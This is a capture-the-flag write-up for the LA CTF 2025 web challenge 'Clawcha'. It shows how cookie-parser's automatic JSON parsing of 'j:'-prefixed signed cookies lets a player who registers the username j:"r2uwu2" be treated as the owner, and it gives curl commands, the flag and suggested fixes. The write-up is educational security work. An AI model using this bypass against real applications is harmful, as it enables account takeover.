# Clawcha Writeup - LA CTF 2025

## The Challenge

Clawcha is a web challenge featuring a gacha claw machine game. You can register an account, log in, and try to grab prizes from the machine. One of those prizes is the flag - but there's a catch: the probability of getting it is `1e-15` (that's 0.000000000000001%).

Unless... you're the **owner**.

The owner account `r2uwu2` has a 100% chance of grabbing the flag. So our goal is clear: somehow become the owner.

## Initial Recon

Looking at the source code (`app.js`), we see a pretty standard Express.js setup:

```javascript
const secret = process.env.SECRET || crypto.randomBytes(16).toString('hex');

const users = new Map([
  ['r2uwu2', {
    username: 'r2uwu2',
    password: secret,  // The owner's password is the same as the cookie signing secret!
    owner: true,
  }],
]);

app.use(cookieParser(secret));
```

So the owner's password equals the secret used to sign cookies. If we could crack that secret, we'd win. But it's randomly generated - no luck there.

The `/claw` endpoint checks if you're the owner:

```javascript
app.post('/claw', (req, res) => {
  const isOwner = res.locals.user?.owner ?? false;
  const item = inventory.gacha(req.body.item);
  const pulled = (item && (Math.random() < item.probability || isOwner))
    ? item
    : null;
  // ...
});
```

And `res.locals.user` gets set by this middleware:

```javascript
app.use((req, res, next) => {
  if (typeof req.signedCookies.username === 'string') {
    if (users.has(req.signedCookies.username)) {
      res.locals.user = users.get(req.signedCookies.username);
    }
  }
  next();
});
```

## What I Tried (And Failed)

I went down several rabbit holes:

- **Prototype pollution** - Blocked by the use of `Map` instead of plain objects
- **Timing attacks on password comparison** - Didn't work even locally with zero network latency
- **Brute forcing the secret** - Cookie signatures use HMAC-SHA256, not happening
- **Type confusion** - All inputs are validated with `typeof` checks

The challenge hint was "solve locally first" - meaning the vulnerability should be observable when running the code yourself.

## The Breakthrough

After staring at the code for way too long, I decided to read the `cookie-parser` library source code. And there it was:

```javascript
function JSONCookie (str) {
  if (typeof str !== 'string' || str.substr(0, 2) !== 'j:') {
    return undefined
  }

  try {
    return JSON.parse(str.slice(2))
  } catch (err) {
    return undefined
  }
}
```

Wait... cookie-parser has a feature where any cookie value starting with `j:` gets **automatically JSON-parsed**?!

This is processed AFTER the cookie signature is verified:

```javascript
req.signedCookies = signedCookies(req.cookies, secrets)
req.signedCookies = JSONCookies(req.signedCookies)  // <-- JSON parsing happens here!
```

## The Attack

Here's the exploit in plain English:

1. I register with the username `j:"r2uwu2"` (yes, that's the literal string)
2. The server creates a new user with that exact username and signs my cookie
3. When I make a request, the cookie is first **unsigned** → I get `j:"r2uwu2"`
4. Then `JSONCookie()` sees it starts with `j:` and JSON-parses the rest
5. `JSON.parse('"r2uwu2"')` returns the string `"r2uwu2"`
6. Now `req.signedCookies.username` is `"r2uwu2"` - the owner's username!
7. The middleware happily looks up `users.get("r2uwu2")` and sets me as the owner
8. I grab the flag with 100% probability

It's like having a name tag that says `j:"VIP"` - security checks your ID, sees your weird name is legit, but then the coat check reads it as JSON and thinks you're actually a VIP.

## The Exploit

```bash
# Register with our sneaky username
curl -c cookies.txt -X POST https://clawcha.chall.lac.tf/login \
  -H "Content-Type: application/json" \
  -d '{"username":"j:\"r2uwu2\"","password":"anything"}'

# Grab the flag
curl -b cookies.txt -X POST https://clawcha.chall.lac.tf/claw \
  -H "Content-Type: application/json" \
  -d '{"item":"flag"}'
```

Note: On the actual challenge server, the simple `j:"r2uwu2"` was already taken by other players. I used `j:"r2uwu2"  ` (with trailing spaces) since JSON.parse is lenient with whitespace.

## Flag

```
lactf{m4yb3_th3_r34l_g4ch4_w4s_l7f3}
```

("maybe the real gacha was life" - deep stuff from a claw machine challenge)

## Lessons Learned

1. **Read the library source code** - The vulnerability wasn't in the challenge code itself, but in how cookie-parser processes values
2. **Understand the full data flow** - The signed cookie value goes through multiple transformations (unsign → JSON parse) before being used
3. **"Solve locally first"** - Running the code locally let me trace exactly what was happening to my cookie values

## The Vulnerability

This is a classic case of **type confusion through implicit parsing**. The server validates that we registered as `j:"r2uwu2"` and signs that value. But a downstream library feature transforms it into something completely different (`"r2uwu2"`), bypassing the authentication logic.

The fix would be to either:
- Disable JSON cookie parsing if you don't need it
- Validate the username format (reject anything starting with `j:`)
- Check the user exists AFTER all cookie transformations are complete

Great challenge that really rewards digging into dependencies!
